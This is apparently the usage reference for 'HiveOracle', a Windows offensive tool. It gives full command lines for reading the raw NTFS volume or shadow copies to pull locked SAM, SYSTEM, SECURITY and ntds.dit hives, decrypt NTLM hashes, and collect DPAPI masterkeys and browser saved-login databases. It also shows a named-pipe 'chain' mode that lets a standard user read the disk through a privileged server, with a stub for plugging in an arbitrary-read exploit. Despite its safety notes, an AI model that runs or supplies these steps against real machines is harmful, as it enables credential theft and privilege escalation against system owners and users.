# HiveOracle — usage reference

Companion to the main [README](../README.md). All sample console lines are **illustrative** (fake paths/hashes). Do not paste real credential dumps into tickets or commits.

---

## Contents

1. [Build](#build)  
2. [Global flags & sources](#global-flags--sources)  
3. [Primary workflow](#primary-workflow)  
4. [Command reference](#command-reference)  
5. [Example sessions](#example-sessions)  
6. [Exit codes](#exit-codes)  
7. [Chain (research only)](#chain-research-only)  
8. [Safety](#safety)  

---

## Build

```bat
cd HiveOracle
tools\build.bat
```

| Artifact | Path |
|----------|------|
| Binary | `out\HiveOracle.exe` |
| Compiler | MSVC x64 (`cl.exe`) |
| Flags | `/O2 /W3 /EHsc /MT` |
| Libs | `advapi32.lib` `bcrypt.lib` |

Edit `tools\build.bat` if Visual Studio is not under the default Community path.

---

## Global flags & sources

### Global

| Flag | Description |
|------|-------------|
| `--quiet` / `-q` | Errors only on stderr |
| `--verbose` / `-v` | Extra engine logs |
| `--delay-ms N` | Sleep N ms between volume read chunks |
| `--max-chunk N` | Cap each `ReadFile` size (default 1 MiB) |
| `--show-hashes` | Print bootkey/NTLM on console (default: redacted) |

### Data source (pick one)

| Flag | Example | Notes |
|------|---------|--------|
| `--volume` | `\\.\C:` | Live mounted volume |
| `--device` | `\\.\PhysicalDrive0` | Whole disk; use with `--part` |
| `--image` | `E:\lab\disk.raw` | Raw/dd image file; use with `--part` |
| `--part N` | `--part 2` | 0-based partition index (GPT/MBR) |

VSS example:

```bat
vssadmin list shadows
HiveOracle.exe grab local --volume \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1 --out out\vss
```

---

## Primary workflow

### 1. Grab (recommended)

Elevated:

```bat
HiveOracle.exe grab local --volume \\.\C: --out out\grab
```

Steps performed:

1. Stream-extract `SAM`, `SYSTEM`, `SECURITY` via raw NTFS  
2. Offline bootkey + SAM user hash decrypt  
3. Write `hashes.txt` + `manifest.json` + `README_WIPE.txt`  

Console shows redacted lines unless `--show-hashes`.

### 2. Wipe

```bat
HiveOracle.exe wipe --dir out\grab
```

Overwrites each file with zeros (best-effort), then deletes files and the directory.

### 3. Offline-only secrets (no volume)

If hives already exist:

```bat
HiveOracle.exe secrets dump --system SYSTEM --sam SAM --out hashes.txt
```

---

## Command reference

### `grab local`

```text
HiveOracle.exe grab local --volume <src> --out <dir> [--show-hashes]
                          [--device|--image ... --part N]
```

| Output file | Description |
|-------------|-------------|
| `SAM` | Registry hive (`regf`) |
| `SYSTEM` | Registry hive |
| `SECURITY` | Registry hive |
| `hashes.txt` | `user:rid:lmhash:nthash:::` + bootkey comment |
| `manifest.json` | name, path, bytes, magic, sha256 |
| `README_WIPE.txt` | Reminder to wipe |

---

### `wipe`

```text
HiveOracle.exe wipe --dir <directory>
```

No volume required. Use only on dump directories you created.

---

### `pack local` / `pack ntds` / `pack collect`

```text
HiveOracle.exe pack local   --volume <src> --out <dir>
HiveOracle.exe pack ntds    --volume <src> --out <dir>
HiveOracle.exe pack collect --volume <src> --out <dir>
```

| Pack | Contents |
|------|----------|
| `local` | SAM + SYSTEM + SECURITY |
| `ntds` | `ntds.dit` + SYSTEM (DC / image); clean fail if missing |
| `collect` | Best-effort user DPAPI masterkeys + Chrome/Edge Login Data |

`grab local` = `pack local` + `secrets dump` in one step.

---

### `secrets dump`

```text
HiveOracle.exe secrets dump --system SYSTEM --sam SAM [--out hashes.txt] [--show-hashes]
```

No elevation required. Operates on hive **files**.

| Console (default) | Console (`--show-hashes`) | `--out` file |
|-------------------|---------------------------|--------------|
| `user:rid:***:***:::` | Full LM/NT hex | Always full hashes |

---

### `file`

```text
HiveOracle.exe file --volume <src> --path <\NTFS\path> --out <file> [--stream NAME]
HiveOracle.exe file --volume <src> --recno <N> --out <file> [--stream NAME]
```

ADS forms:

```bat
--path \tmp\a.txt --stream Zone.Identifier
--path \tmp\a.txt:Zone.Identifier
```

---

### `ls`

```text
HiveOracle.exe ls --volume <src> --path <\directory>
```

Sample:

```text
recno,type,name,size
2329700,file,SAM,131072
2293824,dir,RegBack,0
```

---

### `mft`

```text
HiveOracle.exe mft find    --volume <src> --name SAM [--all] [--max N]
HiveOracle.exe mft list    --volume <src> [--max N] [--substr S] [--deleted]
HiveOracle.exe mft path    --volume <src> --recno N
HiveOracle.exe mft deleted --volume <src> [--max N]
```

`mft path` rebuilds a path by walking `$FILE_NAME` parents (approximate).

---

### `info`

```text
HiveOracle.exe info --volume <src>
```

Sample:

```text
[*] volume ready (direct mode)
    bytes/sector=512  cluster=4096  mft_lcn=786432
    mft_record=1024  mft_runs=14  mft_records~2500000
    total_clusters~80000000  base_offset=0
    opsec delay_ms=0 max_chunk=1048576
```

---

### `disk list`

```text
HiveOracle.exe disk list --device \\.\PhysicalDrive0
HiveOracle.exe disk list --image E:\lab\disk.raw
```

Sample:

```text
index,start_lba,size_lba,type,ntfs,gpt
0,2048,532480,EFI-System,0,1
2,567296,655915663,BasicData/NTFS,1,1
```

Then open a partition as NTFS:

```bat
HiveOracle.exe info --device \\.\PhysicalDrive0 --part 2
```

---

### `bitmap stats`

```text
HiveOracle.exe bitmap stats --volume <src>
```

```text
total_clusters,81989456
free_clusters,23828782
```

---

### `carve regf`

```text
HiveOracle.exe carve regf --volume <src> [--free-only|--all]
              [--max-hits N] [--max-clusters N]
```

Default: free clusters only. Caps prevent full-disk scans.

Sample:

```text
cluster,byte_offset,free,magic
1610,6594560,1,regf
1771,7254016,1,regf
```

---

### `usn dump`

```text
HiveOracle.exe usn dump --volume <src> --out usn.bin [--max-mb N]
```

Extracts `\$Extend\$UsnJrnl:$J`. Default cap **64 MiB** (journal can be huge). Override with `--max-mb`.

---

### `meta logfile` / `meta secure`

```text
HiveOracle.exe meta logfile --volume <src> --out log.bin [--max-mb N]
HiveOracle.exe meta secure  --volume <src> --out sds.bin
```

- `logfile` → `$LogFile` (capped)  
- `secure` → `$Secure:$SDS`  

---

### `hash`

```text
HiveOracle.exe hash --file path\to\file
```

```text
b0f0cfd8...f168  path\to\file
```

---

## Example sessions

### A. Full local grab + wipe

```bat
HiveOracle.exe grab local --volume \\.\C: --out out\grab
dir out\grab
HiveOracle.exe wipe --dir out\grab
```

### B. Single locked canary file

```bat
HiveOracle.exe file --volume \\.\C: --path \tmp\admin_only.txt --out out\canary.bin
fc /b out\canary.bin C:\tmp\admin_only.txt
```

### C. Offline secrets only

```bat
HiveOracle.exe pack local --volume \\.\C: --out out\hives
HiveOracle.exe secrets dump --system out\hives\SYSTEM --sam out\hives\SAM --out out\hives\hashes.txt
HiveOracle.exe wipe --dir out\hives
```

### D. Research chain

```bat
:: Admin terminal
HiveOracle.exe chain --server \\.\C: --persistent

:: Other terminal (may be std user)
HiveOracle.exe chain --client --volume \\.\C: grab local --out out\chain_grab
```

Pipe name: `\\.\pipe\HiveOracle_read` (lab DACL: current user + SYSTEM).

---

## Exit codes

| Code | Meaning |
|------|---------|
| 0 | Success |
| 1 | Usage / bad args |
| 2 | Backend / pipe open failure |
| 3 | `init_volume` failed |
| 4 | Path / object not found |
| 5 | Extract / secrets parse failed |
| 6 | Output directory / wipe I/O failed |

---

## Chain (research only)

Not required for normal dumps.

| Role | Command |
|------|---------|
| Server (privileged) | `chain --server \\.\C: [--persistent]` |
| Client | `chain --client --volume \\.\C: <cmd> ...` |

Protocol (lab):

```text
Request : magic 'READ' (u32) | offset (u64) | size (u32)
Response: status (u32) | size (u32) | data[size]
```

To plug a real arb-read bug: implement `read_fn_t` using `src/backends/primitive_stub.cpp` as a template. See [ARCHITECTURE.md](ARCHITECTURE.md).

---

## Safety

1. Authorized targets only.  
2. Prefer canary files for demos; wipe real hives immediately.  
3. Console redaction does **not** protect `hashes.txt` — wipe the directory.  
4. Do not commit `out/`, `*.bin` hives, or hash dumps.  
5. Online hive extract can be inconsistent; use VSS when integrity matters.  

Threat model: [THREAT_MODEL.md](THREAT_MODEL.md).
